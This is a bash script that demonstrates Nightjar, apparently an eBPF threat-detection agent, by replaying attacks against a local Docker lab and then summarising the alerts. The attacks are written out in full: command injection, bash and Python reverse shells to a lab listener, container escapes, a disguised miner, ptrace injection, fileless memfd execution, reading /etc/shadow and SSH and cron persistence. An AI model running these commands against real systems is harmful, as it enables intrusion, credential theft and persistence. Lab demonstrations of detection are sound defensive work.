#!/usr/bin/env bash
# Live Nightjar demo: starts the agent, then replays real attacks against the
# lab (lab/docker-compose.yml) one by one. Every alert you see is raised live
# by the agent from kernel events. Run as root from the repo root:
#
#   sudo bash demo/demo.sh            # PAUSE=3 between steps by default
set -u
cd "$(dirname "$0")/.."
PAUSE=${PAUSE:-3}
OUT=${OUT:-/tmp/nightjar-demo}
mkdir -p "$OUT"; rm -f "$OUT"/*

B=$'\e[1m'; D=$'\e[2m'; C=$'\e[36m'; Y=$'\e[33m'; R=$'\e[0m'
say()  { printf '\n%s━━ %s%s\n' "$C$B" "$*" "$R"; }
cmd()  { printf '%s$ %s%s\n' "$D" "$*" "$R"; }
step() { say "$1"; cmd "$2"; bash -c "$2" >/dev/null 2>&1; sleep "$PAUSE"; }

docker compose -f lab/docker-compose.yml up -d --wait >/dev/null 2>&1
until docker exec nj-victim nc -z -w 1 listener 8000 2>/dev/null; do sleep 0.3; done

printf '\n%s  NIGHTJAR %s %s eBPF runtime threat detection for Linux and containers%s\n' "$Y$B" "$R" "$D" "$R"
printf '%s  kernel %s · lab: nj-web (vulnerable PHP), nj-victim, nj-listener%s\n' "$D" "$(uname -r)" "$R"
say "Starting the agent (28 eBPF programs, 59 rules)"
cmd "nightjar run -rules rules/ -alerts $OUT/alerts.jsonl"
./bin/nightjar run -rules rules -alerts "$OUT/alerts.jsonl" -stats "$OUT/stats.json" \
  -ready-file "$OUT/ready" -log-file "$OUT/agent.log" &
AGENT=$!
trap 'kill -INT $AGENT 2>/dev/null; wait $AGENT 2>/dev/null' EXIT
until [ -e "$OUT/ready" ]; do sleep 0.1; done
grep -o 'msg="nightjar started".*' "$OUT/agent.log" | cut -c1-160 | head -1
sleep 1

step "1. Web app command injection → the web server spawns a shell" \
  "curl -s 'http://127.0.0.1:8080/?host=127.0.0.1;id'"

step "2. ...and opens a reverse shell (connect → dup2 → exec, linked into one chain)" \
  "curl -s --max-time 6 'http://127.0.0.1:8080/?host=127.0.0.1;bash%20-c%20%22bash%20-i%20%3E%26%20/dev/tcp/listener/4444%200%3E%261%22'"

step "3. Python reverse shell inside a container" \
  "docker exec nj-victim timeout 6 python3 -c 'import socket,os,subprocess;s=socket.create_connection((\"listener\",4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'"

step "4. Container escape: mount, then chroot, from a container with CAP_SYS_ADMIN" \
  "docker run --rm --cap-add SYS_ADMIN --security-opt seccomp=unconfined --security-opt apparmor=unconfined nightjar-lab-victim sh -c 'mount -t tmpfs none /mnt && chroot / true'"

step "5. Container escape: Docker socket mounted into a container" \
  "docker run --rm -v /var/run/docker.sock:/var/run/docker.sock nightjar-lab-victim curl -s --unix-socket /var/run/docker.sock http://localhost/version"

step "6. Crypto-miner: renamed binary dropped in /tmp talking to a pool port" \
  "docker exec nj-victim sh -c 'cp /opt/sim/fake_miner.py /tmp/kworkerd && chmod +x /tmp/kworkerd && /tmp/kworkerd listener 3333 3 -o stratum+tcp://listener:3333'"

step "7. Process injection: ptrace attach + POKEDATA into another process" \
  "docker exec nj-victim python3 /opt/sim/ptrace_probe.py"

step "8. Fileless execution from an anonymous memfd" \
  "docker exec nj-victim python3 /opt/sim/memfd_exec.py"

step "9. Credential access and persistence" \
  "docker exec nj-victim sh -c 'cat /etc/shadow; cat /root/.ssh/id_ed25519.pub >> /root/.ssh/authorized_keys; echo \"* * * * * root true\" > /etc/cron.d/x; rm /etc/cron.d/x'"

sleep 1
kill -INT $AGENT; wait $AGENT 2>/dev/null; trap - EXIT
say "Summary"
jq -r '.rule_id' "$OUT/alerts.jsonl" | sort | uniq -c | sort -rn | awk '{printf "  %3d  %s\n", $1, $2}'
jq -r '"  events: \(.events_total)   kernel drops: \(.kernel_dropped)   agent CPU: \(.agent_cpu_percent_of_one_core * 10 | round / 10)% of one core   RSS: \(.agent_rss_mb | round) MB"' "$OUT/stats.json"
